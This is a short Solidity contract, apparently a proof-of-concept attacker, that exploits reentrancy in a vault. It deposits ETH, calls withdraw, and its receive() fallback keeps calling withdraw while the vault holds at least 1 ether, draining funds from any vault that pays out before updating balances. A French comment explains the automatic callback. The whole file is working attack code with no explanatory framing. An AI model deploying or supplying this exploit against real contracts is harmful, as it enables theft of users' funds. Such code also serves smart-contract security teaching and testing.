// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttacker {
    IVault public immutable vault;

    constructor(address _vault) {
        vault = IVault(_vault);
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    // Appelee automatiquement quand le coffre envoie de l'ETH
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}
